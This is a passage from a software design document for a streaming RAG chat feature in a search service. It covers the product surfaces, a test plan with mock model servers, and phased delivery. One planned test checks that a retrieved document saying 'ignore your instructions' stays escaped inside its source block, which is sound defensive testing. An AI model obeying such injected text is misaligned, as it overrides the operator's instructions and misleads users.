    tens of seconds of a shared node's cores. Those nodes serve every tenant's searches, and #563's
    fair shares are sized for embedding.
  - **Quality.** Small models answer worse from sources and cite worse, and the answer is what
    people judge.
  - **Weights.** Gigabytes per model in every node's cache, against E5's few hundred megabytes.
  - **There is already a way.** Anyone who wants a local model can point `url` at one.

  Revisit if roll gets GPU nodes.

## 6. Surfaces

- **Playground: a Chat tab** next to the comparison.
  - **Setup:** pick an index or application, a retrieval mode (`Config` and `buildRequest` from
    `search-playground.ts`), a completion endpoint (the cluster's `completion`/`chat_completion`
    endpoints), and instructions.
  - **The answer** follows AGENTS.md's AI "thinking" pattern (`components/ask.tsx`): the mark goes
    to `thinking`, the steps ("Searching…", "Writing…") shimmer, the answer streams with a caret,
    and the mark plays `success`.
  - **Sources:** they appear as hit cards (the comparison's rendering) when the `sources` event
    arrives, and each `[n]` links to its card.
  - **"View code":** curl, Python and JavaScript, extending `copyAs`. In phase 1 it's the composed
    flow (search, then `_inference/chat_completion/_stream`, as guides/rag.md does). From phase 2,
    a tab for `_answer` and one for the OpenAI SDK with the cluster as base URL.
  - **Save as profile:** makes the application and profile.
- **CLI:** `roll search chat <cluster> <profile> "question"` streams the answer to the terminal
  with its sources under it (`--json` for the answer object, `--conversation <id>` to continue);
  `roll search chat profiles create|list|delete`. It calls a control route that streams,
  `POST /v1/search/clusters/{id}/chat/{profile}`.
- **MCP.** One tool, `search_chat`, mapped onto that route (tools are routes, `crates/roll-mcp`),
  answering the finished answer object, with its row in `roll-access/src/catalog.rs` (`read` on
  the cluster; the conversation delete is `write`) and a line in docs/mcp.md. Agents can already search and write their own answer with `search_query`. The tool is for
  running a profile the owner set up, so it isn't a priority. The MCP thread adds it.
- **A browser snippet** with a browser key (#358) limited to one profile:

  ```js
  const res = await fetch(`${CLUSTER}/_roll/chat/help/_answer`, {
    method: "POST",
    headers: { Authorization: `ApiKey ${BROWSER_KEY}`, "Content-Type": "application/json" },
    body: JSON.stringify({ question, messages: history, stream: true }),
  });
  // read res.body as server-sent events: sources, delta…, done; render the answer as text
  ```

  It uses `fetch`, because `EventSource` can't POST or set headers. The page's origin must be in
  the cluster's CORS origins (#358).

## 7. Tests and evaluation

No test calls a real model (AGENTS.md). Mock completion servers do the work, as
`crates/code-review/tests/engine.rs` does for roll code's reviewer. `search-es/tests/inference.rs`
already runs OpenAI, Cohere and Anthropic against a mock.

- **`crates/search-es/tests/chat.rs`.** OpenAI and Anthropic mocks that record each upstream body
  and answer a scripted stream. One test per flow:
  - **The prompt's structure:** the profile's instructions in the system message and none from the
    request; sources inside the boundary, the boundary absent from document text; an "ignore your
    instructions" document stays inside its block, escaped.
  - **Retrieval as the caller:** a key with a DLS filter on tenant A. The recorded upstream body
    never holds tenant B's marker string, and B's ids never appear in `sources`.
  - **Budget:** sources past `max_context_tokens` land in `omitted`; `max_output_tokens` is sent;
    the node caps clamp.
  - **Citations:** `[2]` and an invented `[9]` in the mock's answer give `cited: [2]`.
  - **No hits:** no upstream call, `finish_reason: "no_sources"`.
  - **Streaming:** the mock holds its last chunk until the test has read the `sources` event and
    the first `delta`.
  - **Limits:** a browser key past its `chat_cost` gets a 429 before any upstream call (#358).
  - **Usage:** the mock's `usage` reaches the cluster's usage totals.
- **The OpenAI route.** The official `openai` Python client in a container against a node with the
  mock behind the profile, as storage's tests run real S3 tools in Docker.
- **OpenSearch (phase 3).** Differential fixtures against an OpenSearch 3.9 container whose ML
  Commons connector points at the same mock.
- **Retrieval quality.** A small fixture, `crates/search-es/tests/fixtures/chat/help-center/`:
  about 200 short help articles written for roll (no copied corpus) and 40 questions with their
  relevant ids (a third paraphrases sharing no keywords with the answer, 5 the corpus can't
  answer). A test indexes it with E5 (#563: deterministic, no key), runs the default template
  through `_rank_eval` (served), and checks recall@5 against a minimum recorded when it lands,
  which only goes up, like the YAML pass counts. Until #563 lands it runs lexical only.
- **Answer quality** needs a real model. It's a script an owner runs with their own key
  (`scripts/search-chat-eval.sh`), never CI. It asks the 40 questions and reports whether each
  answer cites a relevant source and whether it says "don't know" for the 5 the corpus can't answer.

## 8. Phases

| phase | what | size | lanes |
|---|---|---|---|
| 1 | Real streaming: a streaming `Reply`, `search-server` and the control plane's `request` route passing SSE through, `_inference/*/_stream` streamed. The Playground's Chat tab over composed calls, with "view code". guides/rag.md updated. | ~600 lines Rust, ~800 TypeScript and tests | one search lane (search lock), one dashboard lane; no new routes, no access rows |
| 2 | The engine (`crates/search-es/src/xpack/chat/`): profiles, `_answer` (JSON and SSE), budget, citations, refusals, token metering, the OpenAI route. Browser key limits (needs #358 on main). CLI, the control route and the MCP tool. | ~1,800 lines Rust, ~600 tests, ~400 TypeScript | search lane; the MCP thread for the tool and catalogue row; a Docker run for the `openai` client test |
| 3 | Conversation memory (`.roll-chat-conversations`, `conversation_id`, retention), `rewrite_query`. OpenSearch's processor and `/_plugins/_ml/memory` (needs item 14). | ~2,000 lines Rust, fixtures | search lane; an OpenSearch 3.9 container for the fixtures (Docker lane) |

- **Phase 1 needs no new API.** It is useful alone: an owner can try RAG on their data, and copy
  code that runs on Elasticsearch too.
- **Phase 2 is the product:** a page or app answers from a cluster with one key and no backend.
- **Phase 3 is for OpenSearch customers and for apps that want the server to remember.**
